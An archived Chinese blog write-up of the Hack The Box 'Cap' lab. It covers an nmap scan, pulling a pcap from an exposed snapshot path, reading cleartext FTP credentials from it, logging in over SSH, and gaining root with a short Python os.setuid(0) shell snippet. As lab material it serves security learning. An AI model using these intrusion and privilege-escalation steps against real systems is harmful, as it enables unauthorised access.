---
title: HTB_Cap
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/cap-lewk0.html
published_at: '2025-04-03'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- htb
- 渗透
summary: Capnmap扫一下，开放21ftp端口 尝试匿名登录 登陆失败了，访问一下10.10.10.245 点一下左面的Security Snopshot 尝试了很多数字，只有data/0显示的内容有不同 点击download下载pcap之后用wireshark分析
  比较在意那个FTP里面会不会有登录的用户名密码 明文传输...
license: 版权归原作者所有
content_hash: sha256:89b1dfdd09906c70b1f9bd98fd881cd4ef1b28b105e51d6b33fe3452eb046e34
---

> **原文标题**：HTB_Cap
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/cap-lewk0.html>
> **发布日期**：2025-04-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Cap

nmap扫一下，开放21ftp端口

![image](./images/01.webp)

尝试匿名登录

登陆失败了，访问一下10.10.10.245

![image](./images/02.webp)

点一下左面的Security Snopshot

![image](./images/03.webp)

尝试了很多数字，只有data/0显示的内容有不同

![image](./images/04.webp)

点击download下载pcap之后用wireshark分析

比较在意那个FTP里面会不会有登录的用户名密码

明文传输

![image](./images/05.webp)

```
用户名 nathan
密码 Buck3tH4TF0RM3!
```

得到了用户名密码，ssh登录一下

​`ssh nathan@10.10.10.245`​

![image](./images/06.webp)

先拿到了第一个普通用户的flag

![image](./images/07.webp)

下一步就是找到提权方式

​`find / -perm /6000 2>/dev/null`​

看看有哪些文件可以进行读写

![image](./images/08.webp)

于是可以通过[linPEAS](https://github.com/peass-ng/PEASS-ng/tree/master/linPEAS)来进行提权

![image](./images/09.webp)

于是可以看一下怎么用python改变setuid

```
import os
os.setuid(0)
os.system("/bin/bash")
```

![image](./images/10.webp)

‍
